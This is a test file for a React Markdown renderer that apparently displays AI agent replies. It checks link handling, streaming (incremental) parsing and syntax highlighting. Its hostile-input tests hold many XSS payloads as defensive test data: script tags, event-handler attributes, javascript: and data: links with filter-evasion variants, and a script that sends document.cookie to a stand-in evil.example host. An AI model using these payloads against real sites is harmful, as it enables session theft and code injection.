import { describe, expect, test } from "bun:test";
import { renderToStaticMarkup } from "react-dom/server";
import { Markdown } from "./Markdown";
import { codeTreeText, decodeEntities, fenceLanguage, highlightTree, parseMarkdown, safeHref } from "./parse";

const html = (text: string, streaming = false) => renderToStaticMarkup(<Markdown text={text} streaming={streaming} />);

/** Everything a hostile reply could use to run code or leave the page. */
function expectInert(out: string) {
  expect(out).not.toMatch(/<script/i);
  expect(out).not.toMatch(/<img/i);
  expect(out).not.toMatch(/<iframe/i);
  expect(out).not.toMatch(/<svg/i);
  expect(out).not.toMatch(/<style/i);
  expect(out).not.toMatch(/<form/i);
  // No attribute that starts with "on", and no href or src outside http(s) and mailto.
  // (Quoted attribute values are escaped text: blank them before looking.)
  expect(out.replace(/"[^"]*"/g, '""')).not.toMatch(/<[^>]*\son[a-z]+\s*=/i);
  for (const m of out.matchAll(/\s(?:href|src|action|formaction|xlink:href)="([^"]*)"/gi)) {
    expect(m[1]).toMatch(/^(https?:\/\/|mailto:)/);
  }
}

describe("markdown: hostile input", () => {
  const cases: Record<string, string> = {
    "script tag": "Hello <script>alert(1)</script> world",
    "script block": "<script>\nfetch('https://evil.example/?c=' + document.cookie)\n</script>",
    "img onerror": '<img src=x onerror="alert(1)">',
    "inline handler": '<a href="https://ok.example" onclick="alert(1)">x</a>',
    "svg onload": "<svg onload=alert(1)>",
    "iframe srcdoc": '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    "javascript link": "[click](javascript:alert(1))",
    "javascript link, mixed case": "[click](JaVaScRiPt:alert(1))",
    "javascript link, entity": "[click](javascript&#58;alert(1))",
    "javascript link, entity colon": "[click](javascript&colon;alert(1))",
    "javascript link, tab": "[click](java\tscript:alert(1))",
    "javascript link, leading space": "[click]( javascript:alert(1))",
    "javascript autolink": "<javascript:alert(1)>",
    "vbscript link": "[click](vbscript:msgbox(1))",
    "data link": "[click](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)",
    "data image": "![x](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+)",
    "image with handler title": '![x](https://ok.example/a.png "t\\" onerror=\\"alert(1)")',
    "reference link": "[click][x]\n\n[x]: javascript:alert(1)",
    "file link": "[passwd](file:///etc/passwd)",
    "protocol-relative link": "[x](//evil.example/a)",
    "link title breakout": '[x](https://ok.example "a\\" onmouseover=\\"alert(1)")',
    "html in a table": "| a |\n|---|\n| <img src=x onerror=alert(1)> |",
    "html in a heading": "# <script>alert(1)</script>",
    "html in a list": "- <iframe src=javascript:alert(1)>",
    "html in a quote": "> <style>*{display:none}</style>",
    "html in code": "```html\n<script>alert(1)</script>\n```",
    "html in inline code": "`<script>alert(1)</script>`",
    "form": '<form action="https://evil.example"><input name=q><button>go</button></form>',
    "meta refresh": '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    "base": '<base href="https://evil.example/">',
    "style attribute": '<div style="position:fixed;inset:0;background:url(https://evil.example)">x</div>',
  };
  for (const [name, source] of Object.entries(cases)) {
    test(name, () => {
      expectInert(html(source));
      expectInert(html(source, true));
    });
  }

  test("raw HTML stays readable as text", () => {
    const out = html("Hello <script>alert(1)</script> world");
    expect(out).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
  });

  test("an unsafe link keeps its words and loses its target", () => {
    const out = html("[click me](javascript:alert(1))");
    expect(out).toContain("click me");
    expect(out).not.toContain("<a");
    expect(out).not.toContain("javascript:");
  });

  test("an image is never fetched: it becomes a link, or its words", () => {
    expect(html("![diagram](https://ok.example/d.png)")).toContain('<a href="https://ok.example/d.png"');
    const out = html("![diagram](data:image/png;base64,AAAA)");
    expect(out).toContain("diagram");
    expect(out).not.toContain("data:");
  });
});

describe("safeHref", () => {
  test("allows http, https and mailto only", () => {
    expect(safeHref("https://example.com/a?b=1#c")).toBe("https://example.com/a?b=1#c");
    expect(safeHref("http://example.com")).toBe("http://example.com/");
    expect(safeHref("mailto:a@example.com")).toBe("mailto:a@example.com");
    for (const bad of [
      "javascript:alert(1)",
      "JAVASCRIPT:alert(1)",
      " javascript:alert(1)",
      "java\nscript:alert(1)",
      "java\u0000script:alert(1)",
      "\u0001javascript:alert(1)",
      "data:text/html,<script>alert(1)</script>",
      "vbscript:x",
      "file:///etc/passwd",
      "blob:https://example.com/1",
      "//example.com",
      "/relative",
      "src/main.rs",
      "#anchor",
      "https:example.com",
      "https:///example.com",
      "",
      null,
      undefined,
    ]) {
      expect(safeHref(bad)).toBeUndefined();
    }
  });
});

describe("markdown: what it draws", () => {
  test("links open in a new tab without an opener", () => {
    const out = html("See [the docs](https://example.com/docs).");
    expect(out).toContain('<a href="https://example.com/docs" target="_blank" rel="noopener noreferrer">the docs</a>');
  });

  test("headings, emphasis, inline code", () => {
    const out = html("## Plan\n\nA **bold** and *soft* word with `code` and ~~gone~~.");
    expect(out).toContain('role="heading" aria-level="4" class="md-h md-h2"');
    expect(out).toContain("<strong>bold</strong>");
    expect(out).toContain("<em>soft</em>");
    expect(out).toContain("<code>code</code>");
    expect(out).toContain("<del>gone</del>");
  });

  test("lists, nested lists and task lists", () => {
    const out = html("1. one\n2. two\n   - inner\n\n- [x] done\n- [ ] open");
    expect(out).toContain("<ol>");
    expect(out).toContain("<ul>");
    expect(out).toContain('role="checkbox" aria-checked="true"');
    expect(out).toContain('role="checkbox" aria-checked="false"');
    expect(html("3. three\n4. four")).toContain('<ol start="3">');
  });

  test("tables sit in a scrolling region and keep their alignment", () => {
    const out = html("| name | n |\n|:--|--:|\n| a | 1 |");
    expect(out).toContain('class="md-table-wrap" role="region"');
    expect(out).toContain('<th scope="col" style="text-align:right">n</th>');
    expect(out).toContain("<td>a</td>");
  });

  test("block quotes and rules", () => {
    const out = html("> quoted **text**\n\n---");
    expect(out).toContain("<blockquote><p>quoted <strong>text</strong></p></blockquote>");
    expect(out).toContain("<hr/>");
  });

  test("a fenced block keeps its text exactly and names its language", () => {
    const out = html("```rust\nfn main() {\n    println!(\"<hi> & bye\");\n}\n```");
    expect(out).toContain('data-lang="rust"');
    expect(out).toContain("fn main() {\n    println!(&quot;&lt;hi&gt; &amp; bye&quot;);\n}");
  });

  test("character references become characters, never markup", () => {
    expect(html("a &amp; b &lt;b&gt; &#x1F600; &nbsp;")).toContain("a &amp; b &lt;b&gt; 😀");
    expect(decodeEntities("&lt;script&gt;")).toBe("<script>");
    expect(decodeEntities("&bogus; &#xD800;")).toBe("&bogus; &#xD800;");
  });

  test("a line break tag in a table cell breaks the line", () => {
    expect(html("| a |\n|---|\n| one<br>two |")).toContain("one<br/>two");
  });

  test("fence language", () => {
    expect(fenceLanguage("rust")).toBe("rust");
    expect(fenceLanguage("TS {1,3}")).toBe("ts");
    expect(fenceLanguage('python title="x"')).toBe("python");
    expect(fenceLanguage("")).toBe("");
    expect(fenceLanguage('"><script>')).toBe("");
    expect(fenceLanguage(undefined)).toBe("");
  });
});

describe("markdown: incremental parsing", () => {
  const SOURCE = [
    "# Title",
    "",
    "First paragraph with **bold** text.",
    "",
    "- one",
    "- two",
    "",
    "  continued under two",
    "",
    "| a | b |",
    "|---|---|",
    "| 1 | 2 |",
    "| 3 | 4 |",
    "",
    "```ts",
    "const x = 1;",
    "",
    "const y = 2;",
    "```",
    "",
    "> quote",
    "> more",
    "",
    "1. first",
    "",
    "2. second",
    "",
    "Setext heading",
    "==============",
    "",
    "Last line with a [link](https://example.com).",
    "",
  ].join("\n");

  test("any way of cutting the text into deltas ends in the same blocks as one parse", () => {
    const whole = parseMarkdown(SOURCE);
    for (const step of [1, 2, 3, 7, 13, 64]) {
      let doc = parseMarkdown("");
      for (let end = step; end < SOURCE.length + step; end += step) doc = parseMarkdown(SOURCE.slice(0, end), doc);
      const final = parseMarkdown(SOURCE, doc, true);
      expect(final.blocks.map((b) => b.raw)).toEqual(whole.blocks.map((b) => b.raw));
      expect(final.blocks.map((b) => b.token.type)).toEqual(whole.blocks.map((b) => b.token.type));
      expect(renderToStaticMarkup(<Markdown text={SOURCE} />)).toBe(html(SOURCE));
    }
  });

  test("blocks before the tail keep their identity as text arrives", () => {
    const a = parseMarkdown("# Title\n\nOne.\n\nTwo.\n\nThree is being wri");
    const b = parseMarkdown("# Title\n\nOne.\n\nTwo.\n\nThree is being written now", a);
    expect(b.blocks.length).toBe(4);
    expect(b.blocks[0] === a.blocks[0]).toBe(true);
    expect(b.blocks[1] === a.blocks[1]).toBe(true);
    expect(b.blocks[2] === a.blocks[2]).toBe(true);
    expect(b.blocks[3]).not.toBe(a.blocks[3]);
    expect(b.whole).toBe(false);
  });

  test("a delta re-lexes the tail, not the whole reply", () => {
    let doc = parseMarkdown("");
    let text = "";
    for (let i = 0; i < 400; i++) {
      text += `Paragraph ${i} with some words in it.\n\n`;
      doc = parseMarkdown(text, doc);
    }
    expect(doc.blocks.length).toBe(400);
    expect(doc.stableCount).toBe(398);
    expect(doc.text.length - doc.stableLength).toBeLessThan(100);
  });

  test("the same text returns the same parse", () => {
    const a = parseMarkdown("hello\n\nworld");
    expect(parseMarkdown("hello\n\nworld", a)).toBe(a);
    expect(parseMarkdown("hello\n\nworld", a, true)).toBe(a);
  });

  test("text that is not an extension starts over", () => {
    const a = parseMarkdown("hello\n\nworld");
    const b = parseMarkdown("goodbye", a);
    expect(b.blocks.map((x) => x.raw)).toEqual(["goodbye"]);
    expect(b.whole).toBe(true);
  });

  test("an open fence is a code block from its first line", () => {
    const doc = parseMarkdown("Before\n\n```rust\nfn main() {");
    expect(doc.blocks.map((b) => b.token.type)).toEqual(["paragraph", "code"]);
  });

  test("windows line endings", () => {
    const doc = parseMarkdown("a\r\n\r\nb\r\n");
    expect(doc.blocks.map((b) => b.token.type)).toEqual(["paragraph", "paragraph"]);
    expect(parseMarkdown("a\r\n\r\nb\r\nc", doc).blocks.length).toBe(2);
  });

  test("a reference defined early still resolves in a later delta", () => {
    let doc = parseMarkdown("[docs]: https://example.com/docs\n\nOne.\n\nTwo.\n\nThree.\n\n");
    doc = parseMarkdown(doc.text + "See [docs].", doc);
    const last = doc.blocks[doc.blocks.length - 1];
    expect(JSON.stringify(last?.token)).toContain("https://example.com/docs");
  });
});

describe("highlightTree", () => {
  test("reads highlight.js markup into a tree and keeps the text", () => {
    const tree = highlightTree('<span class="hljs-keyword">const</span> x = <span class="hljs-string">&quot;a &lt; b &amp;&amp; c&quot;</span>;');
    expect(tree).toEqual([{ scope: "hljs-keyword", children: ["const"] }, " x = ", { scope: "hljs-string", children: ['"a < b && c"'] }, ";"]);
    expect(codeTreeText(tree)).toBe('const x = "a < b && c";');
  });

  test("nested scopes", () => {
    const tree = highlightTree('<span class="hljs-function">fn <span class="hljs-title">main</span>()</span>');
    expect(codeTreeText(tree)).toBe("fn main()");
    expect(tree).toEqual([{ scope: "hljs-function", children: ["fn ", { scope: "hljs-title", children: ["main"] }, "()"] }]);
  });

  test("anything that is not a scope span stays text", () => {
    const tree = highlightTree('<script>alert(1)</script><img src=x onerror=alert(1)></span>');
    expect(tree.every((n) => typeof n === "string")).toBe(true);
    expect(codeTreeText(tree)).toBe("<script>alert(1)</script><img src=x onerror=alert(1)>");
  });

  test("real highlight.js output round-trips", async () => {
    const hljs = (await import("highlight.js/lib/common")).default;
    const code = 'fn main() {\n    let v: Vec<&str> = vec!["a<b", "c&d"];\n    println!("{:?}", v); // done\n}\n';
    const tree = highlightTree(hljs.highlight(code, { language: "rust" }).value);
    expect(codeTreeText(tree)).toBe(code);
    expect(tree.some((n) => typeof n !== "string")).toBe(true);
  });
});

describe("fence languages that are also Object.prototype properties", () => {
  // An agent's reply chooses the fence language; these once crashed the transcript.
  test("render as plain code, before and after highlight.js has loaded", async () => {
    const { highlight } = await import("./highlight");
    const { decodeEntities } = await import("./parse");
    for (const lang of ["__proto__", "constructor", "toString", "hasOwnProperty"]) {
      const out = renderToStaticMarkup(<Markdown text={`\`\`\`${lang}\nhello\n\`\`\`\n`} />);
      expect(out).toContain("hello");
      expect(await highlight("hello", lang)).toBeNull();
    }
    expect(decodeEntities("&constructor; &__proto__; &amp;")).toBe("&constructor; &__proto__; &");
  });
});
